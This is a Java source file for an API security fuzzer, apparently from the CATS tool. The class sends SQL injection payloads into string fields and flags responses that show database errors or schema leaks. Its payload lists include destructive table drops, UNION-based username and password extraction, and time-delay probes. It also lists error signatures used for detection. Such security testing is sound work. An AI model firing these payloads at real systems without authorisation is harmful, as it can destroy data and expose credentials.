package com.endava.cats.fuzzer.fields;

import com.endava.cats.annotations.FieldFuzzer;
import com.endava.cats.args.SecurityFuzzerArguments;
import com.endava.cats.fuzzer.executor.SimpleExecutor;
import com.endava.cats.fuzzer.fields.base.BaseSecurityInjectionFuzzer;
import com.endava.cats.fuzzer.fields.base.BooleanInjectionPair;
import com.endava.cats.fuzzer.fields.base.InjectionEvidenceVerifier;
import com.endava.cats.model.CatsResponse;
import com.endava.cats.model.CatsResultFactory.Reason;
import com.endava.cats.model.FuzzingData;
import com.endava.cats.report.TestCaseListener;
import jakarta.inject.Singleton;

import java.util.ArrayList;
import java.util.List;
import java.util.Locale;

/**
 * Fuzzer that sends SQL injection payloads in string fields.
 * <p>
 * This fuzzer tests for SQL injection vulnerabilities by sending common SQL injection
 * payloads and analyzing the response for database error messages or other indicators
 * of successful injection.
 * </p>
 */
@Singleton
@FieldFuzzer
public class SqlInjectionInStringFieldsFuzzer extends BaseSecurityInjectionFuzzer {
    private static final String UNION_SELECT_OUTPUT = "UNION SELECT output";
    private static final String SQL_INJECTION_DETECTED = Reason.SQL_INJECTION.value();

    private static final List<BooleanInjectionPair> TOP_SQL_BOOLEAN_PAIRS = List.of(
            BooleanInjectionPair.andSuffix("SQL single-quote AND", "' AND '1'='1", "' AND '1'='2"),
            BooleanInjectionPair.orSuffix("SQL single-quote OR", "' OR '1'='2", "' OR '1'='1")
    );

    private static final List<BooleanInjectionPair> ALL_SQL_BOOLEAN_PAIRS = List.of(
            BooleanInjectionPair.andSuffix("SQL single-quote AND", "' AND '1'='1", "' AND '1'='2"),
            BooleanInjectionPair.orSuffix("SQL single-quote OR", "' OR '1'='2", "' OR '1'='1"),
            BooleanInjectionPair.andSuffix("SQL commented AND", "' AND 1=1 -- ", "' AND 1=2 -- "),
            BooleanInjectionPair.orSuffix("SQL commented OR", "' OR 1=2 -- ", "' OR 1=1 -- "),
            BooleanInjectionPair.andSuffix("SQL double-quote AND", "\" AND \"1\"=\"1", "\" AND \"1\"=\"2"),
            BooleanInjectionPair.andSuffix("SQL parenthesized AND", "') AND ('1'='1", "') AND ('1'='2")
    );

    private static final List<String> TOP_SQL_INJECTION_PAYLOADS = List.of(
            "' OR '1'='1",
            "' OR '1'='1' --",
            "1 OR 1=1",
            "'; DROP TABLE users--",
            "' UNION SELECT NULL--",
            "admin'--",
            "' OR 1=1#",
            "') OR ('1'='1",
            "' ORDER BY 1--",
            "'; SELECT SLEEP(5)--"
    );

    private static final List<String> ALL_SQL_INJECTION_PAYLOADS = List.of(
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "1' OR '1'='1",
            "1 OR 1=1",
            "' OR 1=1--",
            "' OR 'x'='x",
            "'; DROP TABLE users--",
            "1; DROP TABLE users--",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL, NULL--",
            "' UNION SELECT username, password FROM users--",
            "admin'--",
            "admin' #",
            "' OR ''='",
            "' OR 1=1#",
            "') OR ('1'='1",
            "')) OR (('1'='1",
            "' AND '1'='1",
            "' AND 1=1--",
            "1' AND '1'='1",
            "' OR 'a'='a",
            "') OR ('a'='a",
            "' OR 1=1 LIMIT 1--",
            "' ORDER BY 1--",
            "' ORDER BY 10--",
            "'; WAITFOR DELAY '0:0:5'--",
            "'; SELECT SLEEP(5)--",
            "'; SELECT pg_sleep(5)--",
            "' AND SLEEP(5)--",
            "1' AND SLEEP(5)#"
    );


    /**
     * Creates a new SqlInjectionInStringFieldsFuzzer instance.
     *
     * @param simpleExecutor          the executor used to run the fuzz logic
     * @param testCaseListener        the test case listener for reporting results
     * @param securityFuzzerArguments the security fuzzer arguments
     * @param evidenceVerifier        verifies candidate findings against a baseline response and a replay
     */
    public SqlInjectionInStringFieldsFuzzer(SimpleExecutor simpleExecutor, TestCaseListener testCaseListener,
                                            SecurityFuzzerArguments securityFuzzerArguments,
                                            InjectionEvidenceVerifier evidenceVerifier) {
        super(simpleExecutor, testCaseListener, securityFuzzerArguments, evidenceVerifier);
    }

    @Override
    protected String getInjectionType() {
        return "SQL";
    }

    @Override
    protected List<String> getTopInjectionPayloads() {
        return TOP_SQL_INJECTION_PAYLOADS;
    }

    @Override
    protected List<String> getAllInjectionPayloads() {
        return ALL_SQL_INJECTION_PAYLOADS;
    }

    @Override
    protected String getConfirmableFindingReason() {
        return SQL_INJECTION_DETECTED;
    }

    @Override
    protected List<BooleanInjectionPair> getTopBooleanInjectionPairs() {
        return TOP_SQL_BOOLEAN_PAIRS;
    }

    @Override
    protected List<BooleanInjectionPair> getAllBooleanInjectionPairs() {
        return ALL_SQL_BOOLEAN_PAIRS;
    }

    @Override
    public String description() {
        return "iterate through each string field and send SQL injection payloads to detect SQL injection vulnerabilities";
    }

    private static final List<String> SQL_DRIVER_ERROR_SIGNATURES = List.of(
            "you have an error in your sql syntax",
            "syntax error in sql statement",
            "jdbcsqlsyntaxerrorexception",
            "sqlsyntaxerrorexception",
            "sqlgrammarexception",
            "org.postgresql.util.psqlexception",
            "sqlstate[42",
            "unclosed quotation mark after the character string",
            "unterminated quoted string at or near",
            "quoted string not properly terminated",
            "ora-00933",
            "ora-00907",
            "ora-01756",
            "sqlite3::sqlexception",
            "sqlite_error",
            "near \"'\": syntax error"
    );

    private static final List<String> SQL_ERROR_KEYWORDS = List.of(
            "sql syntax", "syntax error", "unclosed quotation", "unterminated string",
            "unexpected end of sql", "invalid query", "database error", "db error",
            "query failed", "sql error", "warning: mysql", "warning: pg_", "warning: oci_",
            "supplied argument is not a valid", "microsoft sql", "sqlstate"
    );

    private static final List<String> SCHEMA_KEYWORDS = List.of(
            "information_schema", "sys.tables", "syscolumns", "pg_catalog", "pg_class",
            "sqlite_master", "mysql.user", "dual ", "table_schema", "column_name"
    );

    @Override
    protected InjectionDetectionResult detectInjectionEvidence(CatsResponse response, FuzzingData data) {
        String responseBody = response.getBody() != null ? response.getBody().toLowerCase(Locale.ROOT) : "";
        int responseCode = response.getResponseCode();
        String cleanedBody = stripReflectedPayloads(responseBody);

        String driverError = findFirstMatch(cleanedBody, SQL_DRIVER_ERROR_SIGNATURES);
        if (driverError != null) {
            return InjectionDetectionResult.strongEvidence(SQL_INJECTION_DETECTED,
                    "Response contains database driver SQL syntax error signature (%s). Response code: %d"
                            .formatted(driverError, responseCode));
        }

        List<String> indicators = new ArrayList<>();

        if (hasUnionSelectWithData(cleanedBody)) {
            indicators.add(UNION_SELECT_OUTPUT);
        }

        if (containsSchemaDetails(responseBody)) {
            indicators.add("database schema information");
        }

        if (containsSqlErrorMessage(responseBody) && !indicators.isEmpty()) {
            indicators.add("SQL error response");
        }

        if (indicators.size() >= 2) {
            String evidenceSummary = String.join(", ", indicators);
            String message = "Response shows multiple independent SQL indicators (%s). Response code: %d"
                    .formatted(evidenceSummary, responseCode);
            return indicators.contains(UNION_SELECT_OUTPUT)
                    ? InjectionDetectionResult.strongEvidence(SQL_INJECTION_DETECTED, message)
                    : InjectionDetectionResult.weakEvidence(SQL_INJECTION_DETECTED, message);
        }

        return InjectionDetectionResult.notVulnerable();
    }

    private static String stripReflectedPayloads(String responseBody) {
        String cleaned = responseBody;
        for (String payload : ALL_SQL_INJECTION_PAYLOADS) {
            cleaned = cleaned.replace(payload.toLowerCase(Locale.ROOT), "");
        }
        return cleaned;
    }

    private static String findFirstMatch(String text, List<String> patterns) {
        return patterns.stream().filter(text::contains).findFirst().orElse(null);
    }

    private boolean hasUnionSelectWithData(String cleaned) {
        boolean hasUnionSelect = cleaned.contains("union") && cleaned.contains("select");
        if (!hasUnionSelect) {
            return false;
        }

        boolean hasFromClause = cleaned.contains(" from ") || cleaned.contains("from ");
        boolean hasSchemaKeyword = containsAny(cleaned, SCHEMA_KEYWORDS);
        boolean hasColumnStructure = cleaned.contains("|") && cleaned.contains("----");

        return (hasFromClause || hasSchemaKeyword || hasColumnStructure);
    }

    private boolean containsSchemaDetails(String responseBody) {
        return containsAny(responseBody, SCHEMA_KEYWORDS);
    }

    private boolean containsSqlErrorMessage(String responseBody) {
        return containsAny(responseBody, SQL_ERROR_KEYWORDS);
    }

    private boolean containsAny(String responseBody, List<String> keywords) {
        for (String keyword : keywords) {
            if (responseBody.contains(keyword)) {
                return true;
            }
        }
        return false;
    }
}
